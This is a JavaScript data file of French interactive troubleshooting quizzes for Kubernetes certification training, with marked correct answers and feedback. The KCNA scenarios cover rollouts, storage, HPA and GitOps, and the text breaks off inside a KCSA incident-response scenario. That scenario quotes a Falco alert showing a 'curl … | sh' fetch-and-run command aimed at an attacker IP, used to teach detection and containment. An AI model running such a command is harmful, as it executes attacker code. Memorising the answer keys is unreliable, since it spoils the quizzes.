/* Enquêtes interactives CloudPizza. Format : voir assets/js/enquete.js. Un seul choix ok par étape. */
window.CPENQ = [

/* =================================================================== KCNA */
{ id: "rollout-bloque", cert: "kcna",
  titre: "Le rollout qui ne finit jamais",
  accroche: "La version 2.4 de `commandes` devait partir en 5 minutes. Ça fait 20 minutes que `rollout status` attend.",
  decor: "Mardi, 11 h. Malik a fusionné la version 2.4 de `commandes` (nouvelle API de promotions). Argo CD a synchronisé. Bruno passe la tête : « Le site est cassé ? Un client dit que ça rame. »",
  refs: ["kcna/01-kubernetes-fundamentals/02-core-concepts/08-replicaset-deployment", "kcna/03-cloud-native-application-delivery/01-application-delivery/04-strategies-de-deploiement", "kcna/02-container-orchestration/04-troubleshooting/03-describe-events-logs", "kcna/03-cloud-native-application-delivery/01-application-delivery/02-gitops"],
  etapes: [
    { ev: [{ c: `$ kubectl rollout status deploy/commandes
Waiting for deployment "commandes" rollout to finish: 1 out of 3 new replicas have been updated...
$ kubectl get pods -l app=commandes
NAME                         READY   STATUS    RESTARTS   AGE
commandes-6f9b8c7d4-2kq8x    1/1     Running   0          2d
commandes-6f9b8c7d4-9wz4m    1/1     Running   0          2d
commandes-6f9b8c7d4-tt7cd    1/1     Running   0          2d
commandes-7c5d9f8b6-xk2lp    0/1     Running   0          21m` }],
      q: "Bruno s'inquiète. Que lui réponds-tu d'abord ?",
      ch: [
        { t: "Les clients ne sont pas touchés : les 3 anciens Pods sont prêts et le Service n'envoie du trafic qu'aux Pods Ready. Le nouveau Pod, lui, n'est jamais prêt.", ok: true, m: 2,
          fb: "Exact. Avec `maxUnavailable: 0`, le Deployment n'éteint aucun ancien Pod tant que le nouveau n'est pas Ready. Le rollout est bloqué, mais il protège les clients. La lenteur signalée vient d'ailleurs (le client était en 4G dans le métro)." },
        { t: "Le site est en panne : un Pod sur quatre ne fonctionne pas, donc un client sur quatre reçoit une erreur.", m: 8,
          fb: "Non : un Pod qui n'est pas Ready est retiré des endpoints du Service. Il ne reçoit aucune requête." },
        { t: "Il faut supprimer le Pod `commandes-7c5d9f8b6-xk2lp`, il est bloqué.", m: 8,
          fb: "Le ReplicaSet en recréera un identique, qui aura exactement le même problème. On supprime rarement un Pod sans comprendre pourquoi il va mal." },
        { t: "Il faut passer à 6 réplicas pour absorber la charge.", m: 8,
          fb: "Il n'y a pas de problème de charge. Et les nouveaux Pods seraient créés avec le nouveau template : ils ne seraient pas prêts non plus." }
      ] },
    { q: "Que regardes-tu pour comprendre pourquoi le nouveau Pod n'est jamais prêt ?",
      ch: [
        { t: "`kubectl describe pod commandes-7c5d9f8b6-xk2lp` : les événements en bas de la sortie.", ok: true, m: 3,
          ev: [{ c: `$ kubectl describe pod commandes-7c5d9f8b6-xk2lp | tail -4
Events:
  Type     Reason     Age                  From     Message
  Warning  Unhealthy  58s (x240 over 21m)  kubelet  Readiness probe failed: HTTP probe failed with statuscode: 404` }],
          fb: "Les événements disent tout : la readinessProbe reçoit un **404**. L'application tourne (STATUS Running), mais la route testée n'existe pas." },
        { t: "`kubectl get nodes` : un node est peut-être malade.", m: 6,
          fb: "Le Pod est Running : il a été placé et a démarré. Le node n'y est pour rien." },
        { t: "`kubectl logs -l app=commandes --previous`", m: 6,
          ev: [{ c: `$ kubectl logs commandes-7c5d9f8b6-xk2lp --previous
Error from server (BadRequest): previous terminated container "commandes" in pod "commandes-7c5d9f8b6-xk2lp" not found` }],
          fb: "`--previous` montre les logs du conteneur précédent… mais RESTARTS vaut 0 : il n'a jamais redémarré. Les logs actuels pourraient aider ; les événements sont plus directs." },
        { t: "`kubectl get svc commandes -o yaml` : le selector est peut-être faux.", m: 6,
          fb: "Le Service n'a aucun effet sur l'état Ready d'un Pod. Ready dépend uniquement de la readinessProbe." }
      ] },
    { txt: "Malik ouvre les logs du nouveau Pod et le diff de la version 2.4.",
      ev: [{ c: `$ kubectl logs commandes-7c5d9f8b6-xk2lp | tail -3
INFO  routes : /api/v2/commandes, /api/v2/promotions, /ready, /vivant
WARN  GET /pret 404
WARN  GET /pret 404` }],
      q: "Quelle est la cause ?",
      ch: [
        { t: "La 2.4 a renommé la route `/pret` en `/ready`, mais la readinessProbe du Deployment teste toujours `/pret`.", ok: true, m: 2,
          fb: "C'est ça. Le code et le manifeste ont divergé.  La liveness (`/vivant`) passe toujours : c'est pour ça que le Pod ne redémarre pas." },
        { t: "Le conteneur manque de mémoire.", m: 6, fb: "Un manque de mémoire donnerait un `OOMKilled` et des redémarrages, pas un 404." },
        { t: "Le port 8080 est déjà utilisé sur le node.", m: 6, fb: "Chaque Pod a sa propre IP et ses propres ports : deux Pods peuvent écouter sur 8080 sans conflit." },
        { t: "La nouvelle image n'a pas été téléchargée.", m: 6, fb: "On aurait `ErrImagePull` ou `ImagePullBackOff`, pas un Pod Running qui répond 404." }
      ] },
    { q: "Comment répares-tu, sachant que la prod est gérée par Argo CD (selfHeal activé) ?",
      ch: [
        { t: "Dans Git : corriger le chemin de la probe (`/ready`) dans `base/commandes/deployment.yaml`, ouvrir une merge request, fusionner. Argo CD applique.", ok: true, m: 5,
          fb: "En GitOps, on corrige la source de vérité. Si on voulait revenir en arrière, ce serait aussi dans Git (`git revert`)." },
        { t: "`kubectl rollout undo deploy/commandes`", m: 10,
          fb: "Ça marche… pendant une minute. Argo CD voit que le cluster ne correspond plus à Git et réapplique la 2.4 (c'est le selfHeal). En GitOps, le rollback se fait dans Git." },
        { t: "`kubectl edit deploy commandes` pour corriger la probe directement.", m: 10,
          fb: "Même problème : modification manuelle = drift, annulée par Argo CD. Et personne n'en garde la trace." },
        { t: "Supprimer la readinessProbe : le Pod sera prêt tout de suite.", m: 15,
          fb: "Le Pod serait déclaré prêt avant même d'avoir fini de démarrer, et les vraies pannes ne seraient plus détectées. On supprime le garde-fou au lieu de corriger." }
      ] }
  ],
  fin: { txt: "La merge request est fusionnée à 11 h 34. Le nouveau Pod passe Ready, le rollout se termine en 2 minutes. Les clients n'ont rien vu.",
    lecons: ["Un Pod `Running` mais `0/1` = la readinessProbe échoue. Il ne reçoit pas de trafic.",
      "`maxUnavailable: 0` + readinessProbe : une mauvaise version reste bloquée au lieu de casser le site.",
      "Les événements de `kubectl describe` donnent souvent la cause en une ligne.",
      "En GitOps, on corrige et on revient en arrière dans Git, jamais avec `kubectl edit` ou `rollout undo`."] }
},

/* ------------------------------------------------------------------ */
{ id: "postgres-pending", cert: "kcna",
  titre: "La base qui ne veut plus démarrer",
  accroche: "Depuis le changement des machines de recette, `postgres-0` reste Pending. Le disque, lui, est bien là.",
  decor: "Jeudi. Jade a remplacé les 3 nodes de recette par une nouvelle génération de VM, plus économique. Tout est revenu… sauf la base : `postgres-0` est Pending depuis 20 minutes.",
  refs: ["kcna/02-container-orchestration/02-storage/02-pv-pvc", "kcna/02-container-orchestration/02-storage/03-storageclass-et-csi", "kcna/01-kubernetes-fundamentals/04-scheduling/01-kube-scheduler", "kcna/01-kubernetes-fundamentals/02-core-concepts/09-daemonset-statefulset"],
  etapes: [
    { ev: [{ c: `$ kubectl get pods -n recette
NAME          READY   STATUS    RESTARTS   AGE
commandes-…   1/1     Running   0          18m
postgres-0    0/1     Pending   0          19m
$ kubectl get pvc -n recette
NAME                 STATUS   VOLUME         CAPACITY   ACCESS MODES   STORAGECLASS
donnees-postgres-0   Bound    pvc-3e1f9a…    20Gi       RWO            rapide` }],
      q: "Quelle commande lances-tu en premier ?",
      ch: [
        { t: "`kubectl describe pod postgres-0 -n recette`", ok: true, m: 2,
          ev: [{ c: `Events:
  Warning  FailedScheduling  default-scheduler  0/3 nodes are available:
           3 node(s) had volume node affinity conflict. preemption: not eligible` }],
          fb: "Pending = pas encore placé. Le message du scheduler est dans les événements : **volume node affinity conflict**." },
        { t: "`kubectl logs postgres-0 -n recette`", m: 6,
          ev: [{ c: `$ kubectl logs postgres-0 -n recette
(aucune sortie)` }],
          fb: "Un Pod Pending n'a jamais été placé sur un node : aucun conteneur n'a démarré, donc il n'y a pas de logs." },
        { t: "Redémarrer le kubelet des nouveaux nodes.", m: 8,
          fb: "Le kubelet n'intervient qu'une fois le Pod placé sur son node. Ici, c'est le scheduler qui ne trouve aucun node." },
        { t: "Supprimer le Pod pour qu'il soit recréé.", m: 6,
          fb: "Le StatefulSet recrée `postgres-0` avec le même PVC : même problème, même message." }
      ] },
    { txt: "Jade compare le volume et les nodes.",
      ev: [{ c: `$ kubectl get pv pvc-3e1f9a… -o jsonpath='{.spec.nodeAffinity}'
{"required":{"nodeSelectorTerms":[{"matchExpressions":[{"key":"topology.ebs.csi.aws.com/zone","operator":"In","values":["eu-west-3a"]}]}]}}
$ kubectl get nodes -L topology.kubernetes.io/zone
NAME     STATUS   ROLES    AGE   ZONE
w-r1     Ready    <none>   25m   eu-west-3b
w-r2     Ready    <none>   25m   eu-west-3b
w-r3     Ready    <none>   25m   eu-west-3b` }],
      q: "Quelle est la cause ?",
      ch: [
        { t: "Le disque est dans la zone `eu-west-3a`, et tous les nouveaux nodes sont en `eu-west-3b`. Un disque EBS ne peut s'attacher qu'à une machine de sa zone.", ok: true, m: 2,
          fb: "Exactement. Le PV porte une affinité de zone ; le scheduler ne peut placer le Pod que sur un node de cette zone… et il n'y en a plus." },
        { t: "Le PVC n'est pas lié à un volume.", m: 6, fb: "Le PVC est `Bound` : il est bien lié au PV `pvc-3e1f9a…`." },
        { t: "Les nouveaux nodes n'ont pas assez de mémoire.", m: 6, fb: "Le message serait `Insufficient memory`. Ici, c'est un conflit d'affinité du volume." },
        { t: "Les nouveaux nodes ont une taint que postgres ne tolère pas.", m: 6, fb: "Le message serait `had untolerated taint`. Ici, c'est le volume qui impose la zone." }
      ] },
    { q: "Comment rétablir la base de recette sans perdre ses données ?",
      ch: [
        { t: "Ajouter un node dans la zone `eu-west-3a` (ou mieux, répartir les nodes sur plusieurs zones). Sinon, migrer les données via un snapshot vers la zone b.", ok: true, m: 5,
          fb: "Le scheduler place `postgres-0` sur le nouveau node de la zone a, le disque s'y attache, la base redémarre avec ses données." },
        { t: "Supprimer le PVC : le StatefulSet en recréera un dans la bonne zone.", m: 20,
          fb: "Avec `reclaimPolicy: Delete`, supprimer le PVC détruit aussi le disque : toute la base de recette serait perdue. Le nouveau volume serait vide." },
        { t: "Changer `volumeBindingMode` de la StorageClass.", m: 8,
          fb: "`WaitForFirstConsumer` est déjà en place, et ce réglage ne concerne que les **nouveaux** volumes. Il ne déplace pas un disque existant." },
        { t: "Forcer le Pod sur `w-r1` avec `nodeName`.", m: 10,
          fb: "On contourne le scheduler, mais le pilote CSI ne pourra toujours pas attacher un disque de la zone a à une VM de la zone b. Le Pod restera bloqué en ContainerCreating." }
      ] }
  ],
  fin: { txt: "Jade ajoute un node en `eu-west-3a`. Une minute plus tard, `postgres-0` est Running avec toutes ses données. Elle note dans le runbook : « toujours garder au moins un node par zone où il y a des disques ».",
    lecons: ["Pending = le scheduler ne trouve pas de node : la raison est dans les événements de `describe pod`.",
      "Un volume en mode bloc du cloud (EBS…) est attaché à une **zone** : le Pod doit tourner dans cette zone.",
      "`volumeBindingMode: WaitForFirstConsumer` choisit la zone au premier placement ; après, le Pod est lié à cette zone.",
      "Supprimer un PVC avec `reclaimPolicy: Delete`, c'est supprimer les données."] }
},

/* ------------------------------------------------------------------ */
{ id: "hpa-unknown", cert: "kcna",
  titre: "Le HPA qui ne monte pas",
  accroche: "Mi-temps du match, le CPU de `commandes` est à 100 %… et le HPA reste à 3 Pods, avec une cible `<unknown>`.",
  decor: "Dimanche, 21 h 47. Revanche de la finale de la coupe. Cette fois, Sofia est sereine : le HPA de `commandes` doit monter jusqu'à 15 Pods. Pourtant, les temps de réponse explosent.",
  refs: ["kcna/01-kubernetes-fundamentals/04-scheduling/05-autoscaling-hpa-vpa-ca", "kcna/01-kubernetes-fundamentals/04-scheduling/02-requests-limits", "kcna/04-cloud-native-architecture/02-observability/02-prometheus-grafana"],
  etapes: [
    { ev: [{ c: `$ kubectl get hpa commandes
NAME        REFERENCE              TARGETS              MINPODS   MAXPODS   REPLICAS
commandes   Deployment/commandes   cpu: <unknown>/70%   3         15        3
$ kubectl top pods -l app=commandes
NAME                        CPU(cores)   MEMORY(bytes)
commandes-5c8d7b9f6-4dmx2   998m         301Mi
commandes-5c8d7b9f6-8kfp1   1000m        296Mi
commandes-5c8d7b9f6-qz2rt   999m         310Mi` }],
      q: "Que fais-tu en premier ?",
      ch: [
        { t: "`kubectl describe hpa commandes` pour lire ses conditions et ses événements.", ok: true, m: 2,
          ev: [{ c: `Conditions:
  ScalingActive  False  FailedGetResourceMetric  the HPA was unable to compute the replica count:
                 failed to get cpu utilization: missing request for cpu in container "commandes"
                 of Pod "commandes-5c8d7b9f6-4dmx2"` }],
          fb: "Le HPA explique lui-même pourquoi il est inactif : **missing request for cpu**." },
        { t: "Augmenter `maxReplicas` à 30.", m: 8, fb: "Le HPA ne monte même pas à 4 : le plafond n'est pas le problème." },
        { t: "Redémarrer tous les Pods de `commandes`.", m: 10, fb: "On ajoute une coupure en pleine mi-temps, et le HPA restera aveugle." },
        { t: "`kubectl logs deploy/commandes`", m: 6, fb: "Les logs de l'application ne parlent pas du HPA. Le HPA a ses propres conditions et événements." }
      ] },
    { txt: "Sofia ouvre le dernier commit de Malik.",
      ev: [{ c: `$ git show --stat HEAD
commit 9a1c4e2  « commandes 2.4 : laisser l'appli prendre le CPU qu'il lui faut »
 base/commandes/deployment.yaml | 3 ---
$ git show HEAD -- base/commandes/deployment.yaml
-        resources:
-          requests: { cpu: 250m, memory: 256Mi }
-          limits:   { cpu: "1", memory: 512Mi }`, l: "txt" }],
      q: "Pourquoi le HPA affiche-t-il `<unknown>` alors que `kubectl top` fonctionne ?",
      ch: [
        { t: "L'objectif `averageUtilization: 70` est un pourcentage **de la request CPU**. Sans request déclarée, le pourcentage est impossible à calculer.", ok: true, m: 2,
          fb: "Oui. Les métriques existent (metrics-server répond), mais le HPA n'a pas de dénominateur. À savoir : si Malik avait gardé une limit CPU, Kubernetes l'aurait recopiée comme request ; en supprimant tout le bloc, il n'y a plus ni l'une ni l'autre." },
        { t: "metrics-server est en panne.", m: 6, fb: "`kubectl top pods` répond : metrics-server fonctionne." },
        { t: "Le HPA a besoin de limits, et elles ont été supprimées.", m: 6, fb: "Le HPA calcule l'utilisation par rapport aux **requests**. Les limits n'entrent pas dans ce calcul." },
        { t: "Le HPA vise le mauvais Deployment.", m: 6, fb: "La référence `Deployment/commandes` est la bonne, et le message cite bien les Pods de `commandes`." }
      ] },
    { q: "Il reste 10 minutes de mi-temps. Que fais-tu ?",
      ch: [
        { t: "Merge request express qui remet `requests: { cpu: 250m, memory: 256Mi }`. Argo CD synchronise, le HPA retrouve ses calculs et monte les réplicas.", ok: true, m: 6,
          fb: "Le HPA calcule à nouveau 400 % d'utilisation et demande 15 Pods. Le Cluster Autoscaler ajoute deux nodes, et les temps de réponse redeviennent normaux à la reprise du match." },
        { t: "`kubectl scale deploy/commandes --replicas=12`", m: 8,
          fb: "Ça soulage quelques minutes, mais c'est le HPA qui gère ce champ : dès qu'il aura à nouveau des métriques, il reprendra la main. Et sans requests, le scheduler place les Pods à l'aveugle, sur des nodes déjà saturés. La cause reste à corriger." },
        { t: "Remplacer le HPA par un VPA.", m: 12, fb: "Le VPA ajuste les requests des Pods existants (en les recréant) : pas d'ajout de Pods, et pas en 10 minutes." },
        { t: "Supprimer le HPA et attendre la fin du match.", m: 20, fb: "Il ne se passera rien : 3 Pods à 100 % de CPU pendant toute la seconde mi-temps." }
      ] }
  ],
  fin: { txt: "La seconde mi-temps passe sans incident : 14 Pods au plus fort. Sofia ajoute une règle dans la CI : tout conteneur sans requests est refusé avant même la merge request.",
    lecons: ["`<unknown>` dans les TARGETS d'un HPA : lire `kubectl describe hpa`, la raison y est.",
      "L'utilisation CPU d'un HPA se calcule par rapport aux **requests** : pas de requests, pas d'autoscaling sur ce critère.",
      "Les requests servent aussi au scheduler pour placer les Pods : c'est le réglage le plus important d'un conteneur.",
      "Quand un HPA gère un Deployment, il est maître du nombre de réplicas : `kubectl scale` est vite annulé."] }
},

/* ------------------------------------------------------------------ */
{ id: "gitops-fantome", cert: "kcna",
  titre: "Le scale fantôme",
  accroche: "Jade passe le front à 6 Pods pour une promo. Une minute plus tard, il en reste 3. Personne n'a rien touché.",
  decor: "Vendredi, 18 h. Bruno lance une promo « 2 pizzas achetées, la 3e offerte » à la radio. Jade anticipe : `kubectl scale deploy/front --replicas=6`. À 18 h 01, il n'y a plus que 3 Pods.",
  refs: ["kcna/03-cloud-native-application-delivery/01-application-delivery/02-gitops", "kcna/01-kubernetes-fundamentals/02-core-concepts/05-modele-declaratif-reconciliation", "kcna/01-kubernetes-fundamentals/03-administration/04-labels-selectors-annotations"],
  etapes: [
    { ev: [{ c: `$ kubectl get events --sort-by=.lastTimestamp | grep front | tail -3
18:00:04  Normal  ScalingReplicaSet  deployment/front  Scaled up replica set front-8d7f6c5b4 to 6
18:00:58  Normal  ScalingReplicaSet  deployment/front  Scaled down replica set front-8d7f6c5b4 to 3
$ kubectl get hpa
NAME        REFERENCE              TARGETS        MINPODS   MAXPODS   REPLICAS
commandes   Deployment/commandes   cpu: 41%/70%   3         15        3` }],
      q: "Qui a remis le front à 3 ?",
      ch: [
        { t: "Regarder qui gère l'objet : ses annotations et labels, puis l'état de l'Application Argo CD.", ok: true, m: 3,
          ev: [{ c: `$ kubectl get deploy front -o jsonpath='{.metadata.annotations}' | tr ',' '\\n' | grep argocd
"argocd.argoproj.io/tracking-id":"cloudpizza-prod:apps/Deployment:cloudpizza/front"
$ argocd app get cloudpizza-prod | grep -E "Sync|Policy"
Sync Policy:    Automated (Prune, SelfHeal)
Sync Status:    Synced to main (4e8b21f)` }],
          fb: "Le Deployment est suivi par Argo CD, avec **selfHeal**. Git dit `replicas: 3` : Argo CD a corrigé l'écart que Jade venait de créer." },
        { t: "Un HPA a réduit le nombre de Pods.", m: 6, fb: "La liste des HPA ne contient que `commandes`. Aucun HPA ne gère le front." },
        { t: "Le scheduler a manqué de place et a supprimé des Pods.", m: 6, fb: "Le scheduler ne supprime jamais de Pods pour manque de place : ils restent Pending. Et l'événement vient du Deployment (scale down)." },
        { t: "Un bug du contrôleur de ReplicaSet.", m: 6, fb: "Le contrôleur a fait ce qu'on lui demandait : le champ `replicas` du Deployment est repassé à 3. La question est : qui l'a modifié ?" }
      ] },
    { q: "Comment obtenir durablement 6 Pods pendant la promo ?",
      ch: [
        { t: "Modifier `replicas` du front dans `environnements/prod/kustomization.yaml`, merge request, fusion. Argo CD applique.", ok: true, m: 5,
          fb: "Git est la source de vérité : on change Git. Et c'est tracé (qui, quand, pourquoi), ce qui aidera Bruno à savoir combien la promo a coûté." },
        { t: "Désactiver le selfHeal d'Argo CD pour la soirée.", m: 10, fb: "Le cluster et Git divergent sans que personne ne le sache, et il faudra penser à le réactiver. On perd la garantie du GitOps." },
        { t: "Relancer `kubectl scale` toutes les 30 secondes avec un script.", m: 12, fb: "Une bataille entre un script et Argo CD : le nombre de Pods va osciller toute la soirée." },
        { t: "Supprimer le Deployment et le recréer à la main.", m: 20, fb: "Coupure du front, et Argo CD (prune + selfHeal) le recréera depuis Git de toute façon." }
      ] },
    { q: "Pour la prochaine promo, quelle solution évite d'y penser ?",
      ch: [
        { t: "Ajouter au front un HPA (déclaré dans Git) et retirer `replicas` de Git pour ce Deployment, afin que le HPA en soit seul maître.", ok: true, m: 3,
          fb: "Le nombre de Pods suit alors la charge réelle. Sans ce retrait, Git (replicas: 3) et le HPA se disputeraient le même champ." },
        { t: "Mettre `replicas: 6` en permanence.", m: 6, fb: "Ça marche, mais on paie 6 Pods toute l'année pour deux soirs de promo." },
        { t: "Donner à Jade le droit de modifier la prod à la main.", m: 8, fb: "Le problème n'est pas un droit : c'est le modèle GitOps. Toute modification manuelle sera annulée." },
        { t: "Planifier un CronJob qui lance `kubectl scale` le vendredi.", m: 8, fb: "Argo CD l'annulera aussi. Si on veut planifier, on le fait dans Git, ou avec un outil d'autoscaling événementiel comme KEDA." }
      ] }
  ],
  fin: { txt: "La merge request passe à 18 h 04. La promo est un succès : 2 300 commandes en une heure, sans ralentissement.",
    lecons: ["Un objet qui « revient tout seul » à son état d'avant : cherche le réconciliateur (Argo CD, Flux, un opérateur, un HPA).",
      "Avec `selfHeal`, toute modification manuelle est un écart (drift) corrigé automatiquement.",
      "En GitOps, même une urgence passe par Git : c'est rapide, tracé et réversible.",
      "Un champ doit avoir un seul maître : Git **ou** le HPA pour `replicas`, pas les deux."] }
},

/* ------------------------------------------------------------------ */
{ id: "rotation-mot-de-passe", cert: "kcna",
  titre: "La rotation du mot de passe",
  accroche: "Jade change le mot de passe de la base. Les anciens Pods marchent. Les nouveaux plantent. Pourquoi ?",
  decor: "Lundi, 10 h. Pour l'audit annuel, Jade doit changer le mot de passe PostgreSQL. Elle modifie le Secret `postgres-secret`, puis redémarre `postgres`. Tout va bien… jusqu'à ce que le HPA ajoute un Pod `commandes`.",
  refs: ["kcna/01-kubernetes-fundamentals/02-core-concepts/11-configmap-secret", "kcna/01-kubernetes-fundamentals/02-core-concepts/09-daemonset-statefulset", "kcna/02-container-orchestration/04-troubleshooting/02-lire-les-etats-des-pods"],
  etapes: [
    { ev: [{ c: `$ kubectl get pods -l app=commandes
NAME                         READY   STATUS             RESTARTS      AGE
commandes-5c8d7b9f6-4dmx2    1/1     Running            0             3d
commandes-5c8d7b9f6-8kfp1    1/1     Running            0             3d
commandes-5c8d7b9f6-qz2rt    1/1     Running            0             3d
commandes-5c8d7b9f6-w9h2c    0/1     CrashLoopBackOff   4 (31s ago)   3m
$ kubectl logs commandes-5c8d7b9f6-w9h2c --previous | tail -1
FATAL: password authentication failed for user "commandes"` }],
      q: "Les 4 Pods ont le même template. Pourquoi seul le nouveau plante ?",
      ch: [
        { t: "Le mot de passe est lu dans une variable d'environnement, figée au démarrage : les anciens Pods ont toujours l'ancien, le nouveau a reçu le nouveau.", ok: true, m: 2,
          fb: "Exact. Une variable issue d'un Secret n'est jamais mise à jour dans un conteneur qui tourne. Les anciens Pods ont démarré il y a 3 jours, avec l'ancien mot de passe… et il fonctionne encore !" },
        { t: "Le nouveau Pod est sur un node défectueux.", m: 6, fb: "Le message vient de PostgreSQL : la connexion réseau fonctionne, c'est l'authentification qui échoue." },
        { t: "Le Secret n'est pas monté dans le nouveau Pod.", m: 6, fb: "Si le Secret ou sa clé manquait, le Pod serait en `CreateContainerConfigError` et ne démarrerait même pas." },
        { t: "Les anciens Pods ont un cache qui leur évite de se connecter.", m: 6, fb: "Ils se connectent bien à la base, avec un mot de passe qui marche : l'ancien." }
      ] },
    { txt: "Donc la base accepte toujours l'**ancien** mot de passe… alors que Jade a bien modifié le Secret et redémarré postgres.",
      ev: [{ c: `$ kubectl get statefulset postgres -o jsonpath='{.spec.template.spec.containers[0].env}'
[{"name":"POSTGRES_PASSWORD","valueFrom":{"secretKeyRef":{"key":"password","name":"postgres-secret"}}}]
$ kubectl logs postgres-0 | head -2
PostgreSQL Database directory appears to contain a database; Skipping initialization
LOG:  database system is ready to accept connections` }],
      q: "Pourquoi le nouveau mot de passe n'a-t-il pas été pris en compte par PostgreSQL ?",
      ch: [
        { t: "`POSTGRES_PASSWORD` ne sert qu'à initialiser une base **vide**. Le volume persistant contient déjà la base, avec l'ancien mot de passe : l'initialisation est sautée.", ok: true, m: 2,
          fb: "C'est tout l'intérêt d'un volume persistant : la base survit au redémarrage… y compris son ancien mot de passe. Le log le dit : « Skipping initialization »." },
        { t: "Le StatefulSet n'a pas été redémarré.", m: 6, fb: "Il l'a été (le log de démarrage est récent). Mais redémarrer ne suffit pas." },
        { t: "La valeur du Secret n'a pas été encodée en base64.", m: 6, fb: "Avec `stringData`, Kubernetes encode lui-même. Et le nouveau Pod `commandes` a bien reçu la nouvelle valeur." },
        { t: "Le PVC a été supprimé au redémarrage.", m: 6, fb: "Dans ce cas la base serait vide, initialisée avec le **nouveau** mot de passe… et toutes les commandes perdues. Le log dit l'inverse." }
      ] },
    { q: "Comment terminer la rotation proprement ?",
      ch: [
        { t: "Changer le mot de passe **dans** PostgreSQL (`ALTER USER commandes PASSWORD '…'`), puis `kubectl rollout restart deploy/commandes` pour que tous les Pods relisent le Secret.", ok: true, m: 5,
          fb: "La base accepte le nouveau mot de passe, et le redémarrage progressif donne la nouvelle valeur à tous les Pods, sans coupure." },
        { t: "Remettre l'ancien mot de passe dans le Secret.", m: 8, fb: "Le Pod qui plante repart… mais la rotation demandée par l'audit n'est pas faite." },
        { t: "Supprimer le PVC de postgres pour forcer l'initialisation.", m: 30, fb: "Toutes les commandes, tous les clients, tout l'historique : effacés. Jamais pour changer un mot de passe !" },
        { t: "Redémarrer seulement les 3 anciens Pods.", m: 15, fb: "Ils recevraient le nouveau mot de passe, que la base refuse : on passe de 1 à 4 Pods en échec." }
      ] }
  ],
  fin: { txt: "À 10 h 40, la rotation est terminée. Jade écrit la procédure : « 1. changer dans la base, 2. changer le Secret, 3. rollout restart ». Sofia ajoute : « À terme, un coffre et des identifiants à durée de vie courte. » (La KCSA y reviendra.)",
    lecons: ["Une variable d'environnement venant d'un Secret ou d'un ConfigMap est lue au démarrage du conteneur, jamais mise à jour ensuite.",
      "Un fichier monté depuis un Secret est mis à jour (avec un délai), sauf avec `subPath`. L'application doit quand même le relire.",
      "Les variables d'initialisation d'une image (comme `POSTGRES_PASSWORD`) ne servent qu'au premier démarrage, sur un volume vide.",
      "`kubectl rollout restart` relance tous les Pods d'un Deployment progressivement, sans coupure."] }
},

/* =================================================================== KCSA */
{ id: "falco-3h", cert: "kcsa",
  titre: "L'alerte de 3 h du matin",
  accroche: "Falco signale un shell dans un conteneur `commandes`. Personne n'est censé travailler à cette heure-là.",
  decor: "Mercredi, 3 h 12. Le téléphone d'Inès vibre : une alerte Falco de priorité Warning sur la prod. Elle réveille Jade.",
  refs: ["kcsa/05-platform-security/07-observability/01-detecter-a-l-execution", "kcsa/03-kubernetes-security-fundamentals/08-audit-logging/01-politique-d-audit", "kcsa/04-kubernetes-threat-model/02-malicious-code-execution/01-code-malveillant", "kcsa/05-platform-security/01-supply-chain-security/02-signer-et-attester"],
  etapes: [
    { ev: [{ c: `03:12:44 Warning Shell lancé par un processus applicatif
  (user_uid=10001 proc=sh parent=java cmdline="sh -c curl -s http://203.0.113.66/x | sh"
   container=commandes k8s.pod=commandes-5c8d7b9f6-qz2rt k8s.ns=cloudpizza)`, l: "txt" }],
      q: "Quel est ton premier réflexe ?",
      ch: [
        { t: "Vérifier dans le journal d'audit si quelqu'un a fait un `kubectl exec` (ou `kubectl debug`) sur ce Pod.", ok: true, m: 3,
          ev: [{ c: `$ jq -c 'select(.objectRef.name=="commandes-5c8d7b9f6-qz2rt"
      and (.objectRef.subresource=="exec" or .objectRef.subresource=="ephemeralcontainers"))' audit.log
(aucun résultat)` }],
          fb: "Bonne démarche : on distingue d'abord un geste humain légitime d'une attaque. Aucun `exec`, aucun conteneur éphémère sur ce Pod." },
        { t: "Supprimer le Pod immédiatement.", m: 15,
          fb: "On perd les preuves (processus, fichiers, connexions) et le ReplicaSet recrée un Pod identique, tout aussi vulnérable. On confine d'abord, on supprime après." },
        { t: "Classer l'alerte : c'est sûrement un faux positif.", m: 20, fb: "Un shell qui télécharge et exécute un script, lancé par la JVM, à 3 h du matin : c'est l'inverse d'un faux positif." },
        { t: "Redémarrer Falco, il s'est peut-être emballé.", m: 10, fb: "Falco a fait son travail. Le redémarrer ne fait que perdre du temps." }
      ] },
    { txt: "Jade regarde les connexions réseau refusées au même moment.",
      ev: [{ c: `$ hubble observe --pod cloudpizza/commandes-5c8d7b9f6-qz2rt --verdict DROPPED --since 10m
Nov 20 03:12:44.512: cloudpizza/commandes-5c8d7b9f6-qz2rt:43122 -> 203.0.113.66:80 (world)
                     policy-verdict:none EGRESS DENIED (TCP Flags: SYN)` }],
      q: "Aucun `exec`, et le parent du shell est `java`. Qu'en conclus-tu ?",
      ch: [
        { t: "Le shell a été lancé par l'application elle-même : quelqu'un exécute du code à distance (RCE) à travers une faille de `commandes`.", ok: true, m: 2,
          fb: "Oui. Bonne nouvelle : la NetworkPolicy `commandes-sortie` a bloqué le téléchargement du script. La défense en profondeur a fonctionné, mais la faille existe." },
        { t: "Un admin s'est connecté en SSH au node et a lancé un shell dans le conteneur avec le runtime.", m: 8, fb: "Dans ce cas, le parent du shell serait le runtime (runc, containerd-shim), pas `java`. Et ce serait aussi un incident." },
        { t: "C'est une sonde liveness de type `exec`.", m: 6, fb: "Les sondes de `commandes` sont de type `httpGet`. Et une sonde `exec` est lancée par le runtime, pas par la JVM." },
        { t: "C'est un `kubectl debug` d'un développeur.", m: 6, fb: "Il apparaîtrait dans l'audit (sous-ressource `ephemeralcontainers`). L'audit est vide." }
      ] },
    { q: "Comment confiner sans perdre les preuves ?",
      ch: [
        { t: "Retirer le label `app` du Pod (il sort du Service, et le ReplicaSet crée un Pod sain), lui appliquer une NetworkPolicy de quarantaine, puis capturer les preuves.", ok: true, m: 5,
          fb: "Le Pod suspect n'a plus de trafic ni de réseau, mais il tourne encore : Inès peut l'analyser. Le service continue pour les clients." },
        { t: "`kubectl scale deploy/commandes --replicas=0`", m: 20, fb: "Plus personne ne peut commander, et tous les Pods (et leurs preuves) disparaissent." },
        { t: "Supprimer le Deployment `commandes`.", m: 25, fb: "Coupure totale, preuves perdues, et Argo CD le recrée depuis Git… avec la même faille." },
        { t: "Ouvrir un shell dans le Pod suspect pour regarder ce qu'il s'y passe.", m: 8, fb: "Tu modifies la scène de crime et tu interagis avec un conteneur contrôlé par l'attaquant. On préfère confiner, puis analyser une copie (checkpoint, capture du système de fichiers)." }
      ] },
